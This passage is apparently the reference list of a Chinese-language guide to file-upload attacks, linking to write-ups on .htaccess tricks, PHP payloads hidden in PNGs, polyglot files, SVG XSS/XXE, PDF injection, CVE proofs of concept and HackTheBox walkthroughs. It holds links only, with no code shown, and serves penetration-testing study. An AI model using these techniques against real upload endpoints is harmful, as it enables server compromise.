- [silentsignal — file-upload-unzip](https://blog.silentsignal.eu/2014/01/31/file-upload-unzip/)

### 语言与中间件

- [HackTricks — PHP tricks（`.htaccess`）](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html#rce-via-htaccess)
- [知乎 — `.user.ini` 技巧](https://zhuanlan.zhihu.com/p/474484548)
- [FreeBuf — `spl_autoload_register()` 利用](https://www.freebuf.com/articles/network/160343.html)
- [HackTricks — IIS `.config` 执行](https://hacktricks.wiki/network-services-pentesting/pentesting-web/iis-internet-information-services.html#execute-config-files)

### 图像与文件格式

- [Synacktiv — Persistent PHP payloads in PNGs](https://www.synacktiv.com/publications/persistent-php-payloads-in-pngs-how-to-inject-php-code-in-an-image-and-keep-it-there.html)
- [astrolock — gen_plte_png.php](https://github.com/synacktiv/astrolock/blob/main/payloads/generators/gen_plte_png.php)
- [astrolock — gen_idat_png.php](https://github.com/synacktiv/astrolock/blob/main/payloads/generators/gen_idat_png.php)
- [astrolock — gen_tEXt_png.php](https://github.com/synacktiv/astrolock/blob/main/payloads/generators/gen_tEXt_png.php)
- [Wikipedia — Gifar](https://en.wikipedia.org/wiki/Gifar)
- [Medium — Polyglot files: a hacker's best friend](https://medium.com/swlh/polyglot-files-a-hackers-best-friend-850bf812dd8a)
- [Doyensec — CSPT file upload（JSON 伪装 PDF）](https://blog.doyensec.com/2025/01/09/cspt-file-upload.html)
- [Exploit-DB — 39767（ImageTragick）](https://www.exploit-db.com/exploits/39767)
- [idontplaydarts — Encoding web shells in PNG IDAT chunks](https://web.archive.org/web/20250622061141/http://idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks/)
- [blog.orange.tw — The Art of PHP](https://blog.orange.tw/posts/2025-08-the-art-of-php-ch/)

### 链式攻击（XSS / XXE / SSRF / PDF）

- [HackTricks — Command Injection](https://hacktricks.wiki/pentesting-web/command-injection.html)
- [HackTricks — SVG XSS](https://hacktricks.wiki/pentesting-web/xss-cross-site-scripting/#xss-uploading-files-svg)
- [HackTricks — SVG XXE](https://hacktricks.wiki/pentesting-web/xxe-xee-xml-external-entity.html#svg---file-upload)
- [HackTricks — SVG Open Redirect](https://hacktricks.wiki/pentesting-web/open-redirect.html#open-redirect-uploading-svg-files)
- [allanlw — svg-cheatsheet](https://github.com/allanlw/svg-cheatsheet)
- [HackTricks — XSS abusing service workers](https://hacktricks.wiki/pentesting-web/xss-cross-site-scripting/#abusing-service-workers)
- [iplogger.org — invisible logger](https://iplogger.org/invisible/)
- [HackTricks — PDF upload XXE & CORS bypass](https://hacktricks.wiki/en/pentesting-web/file-upload/pdf-upload-xxe-and-cors-bypass.html)
- [HackTricks — PDF injection](https://hacktricks.wiki/pentesting-web/xss-cross-site-scripting/pdf-injection.html)
- [EICAR — 测试文件](https://secure.eicar.org/eicar.com.txt)
- [Twitter @SalahHasoneh1 — 上传 TOP 10 攻击思路](https://twitter.com/SalahHasoneh1/status/1281274120395685889)

### CVE 与案例

- [Chocapikk — CVE-2026-21858（n8n Content-Type 混淆任意文件读取）](https://github.com/Chocapikk/CVE-2026-21858)
- [rcesecurity — When Audits Fail（TRUfusion 预授权漏洞，2025/09）](https://www.rcesecurity.com/2025/09/when-audits-fail-four-critical-pre-auth-vulnerabilities-in-trufusion-enterprise/)
- [Doyensec — Dirty arbitrary file write to RCE（2023/02/28）](https://blog.doyensec.com/2023/02/28/new-vector-for-dirty-arbitrary-file-write-2-rce.html)
- [usd HeroLab — Gibbon LMS arbitrary file write（usd-2023-0025）](https://herolab.usd.de/security-advisories/usd-2023-0025/)
- [NVD — CVE-2023-45878](https://nvd.nist.gov/vuln/detail/CVE-2023-45878)
- [0xdf — HTB: TheFrizz](https://0xdf.gitlab.io/2025/08/23/htb-thefrizz.html)
- [NVD — CVE-2024-21546](https://nvd.nist.gov/vuln/detail/CVE-2024-21546)
- [gist — ImHades101（LFM `.php.` bypass PoC）](https://gist.github.com/ImHades101/338a06816ef97262ba632af9c78b78ca)
- [0xdf — HTB Environment（UniSharp LFM upload → PHP RCE）](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [0xdf — HTB Media（NTFS junction → webroot RCE）](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [Microsoft — mklink 命令参考](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [0xdf — HTB Certificate（ZIP NUL-name / stacked ZIP）](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)
- [rcesecurity — When Audits Fail（TRUfusion SSRF → RCE，2026/02）](https://www.rcesecurity.com/2026/02/when-audits-fail-from-pre-auth-ssrf-to-rce-in-trufusion-enterprise/)
- [腾讯云开发者社区 — article/1944142](https://cloud.tencent.com/developer/article/1944142)